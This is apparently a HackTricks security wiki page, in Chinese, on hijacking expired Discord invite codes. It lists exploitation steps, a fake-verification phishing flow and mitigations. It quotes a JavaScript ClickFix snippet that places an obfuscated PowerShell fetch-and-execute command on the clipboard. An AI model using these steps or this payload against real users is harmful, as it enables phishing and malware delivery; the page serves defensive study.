# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord 邀请劫持

{{#include ../../banners/hacktricks-training.md}}

Discord 邀请劫持利用了自定义个性化链接的复用规则：已过期的临时邀请代码，或已删除且仅由小写字母和数字组成的永久代码，都可能被注册为 Level 3 加成服务器的个性化链接。当原服务器失去 Level 3 加成时，其自定义个性化链接也可能变为可用；对于大写形式的临时邀请，攻击者可以在普通邀请仍有效时，预先注册其小写形式的个性化链接， 但只有在该邀请过期后，重定向才会开始。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>邀请类型与劫持风险

观察到的风险因邀请类型而异：<sup>[[1]](#references)[[2]](#references)</sup>

| 邀请类型           | 是否可劫持？ | 条件 / 备注                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| 临时邀请链接 | ✅          | 过期后，该代码会变为可用，并可由拥有加成的服务器重新注册为个性化 URL。 |
| 永久邀请链接 | ⚠️          | 如果已删除且仅由小写字母和数字组成，该代码可能会再次变为可用。        |
| 自定义个性化链接    | ✅          | 如果原服务器失去 Level 3 加成，其个性化邀请链接就会变为可供新注册的状态。    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>利用步骤

1. 侦察
   - 监控公开来源（论坛、社交媒体、Telegram 频道），查找符合 `discord.gg/{code}` 或 `discord.com/invite/{code}` 模式的邀请链接。<sup>[[1]](#references)</sup>
   - 收集关注的邀请代码（临时或个性化）。<sup>[[1]](#references)</sup>
2. 预先注册
   - 创建一个拥有 Level 3 加成权限的 Discord 服务器，或使用现有服务器。<sup>[[1]](#references)[[2]](#references)</sup>
   - 在 **服务器设置 → 个性化 URL** 中，尝试指定目标邀请代码。如果获准，该代码就会被恶意服务器占用。<sup>[[1]](#references)</sup>
3. 启动劫持
   - 对于临时邀请，请等待原邀请过期（如果你控制来源，也可以手动删除该邀请）。<sup>[[1]](#references)</sup>
   - 对于包含大写字母的代码，可以立即认领其小写形式，但只有在代码过期后才会启用重定向。<sup>[[1]](#references)</sup>
4. 隐蔽重定向
   - 劫持生效后，访问旧链接的用户会被无缝转到攻击者控制的服务器。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>通过 Discord 服务器实施钓鱼

1. 限制服务器频道，使用户只能看到 **#verify** 频道。<sup>[[1]](#references)</sup>
2. 部署机器人（例如 **Safeguard#0786**），提示新用户通过 OAuth2 验证身份。<sup>[[1]](#references)</sup>
3. 机器人会将用户重定向到钓鱼网站（例如 `captchaguard.me`），并伪装成 CAPTCHA 或验证步骤。<sup>[[1]](#references)</sup>
4. 实施 **ClickFix** 用户体验诱骗：<sup>[[1]](#references)</sup>
   - 显示 CAPTCHA 验证失败的提示。
   - 引导用户打开 **Win+R** 对话框，粘贴预先准备好的 PowerShell 命令，然后按 Enter。

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>ClickFix 剪贴板注入示例

该活动使用 JavaScript 将恶意 PowerShell 命令复制到剪贴板：<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

这种方法无需直接下载文件，并利用用户熟悉的界面元素来降低其警惕。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>缓解措施

- 优先使用永久邀请链接，并确保代码至少包含一个大写字母；删除的含大写字母的永久代码无法作为自定义链接重复使用。<sup>[[1]](#references)</sup>
- 定期轮换邀请代码并撤销旧链接。
- 监控 Discord 服务器加成状态和自定义 URL 的认领情况。<sup>[[1]](#references)[[2]](#references)</sup>
- 教育用户核实服务器真实性，并避免执行从剪贴板粘贴的命令。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [从信任到威胁：被劫持的 Discord 邀请链接被用于多阶段恶意软件投递](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [自定义邀请链接 – Discord 支持](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
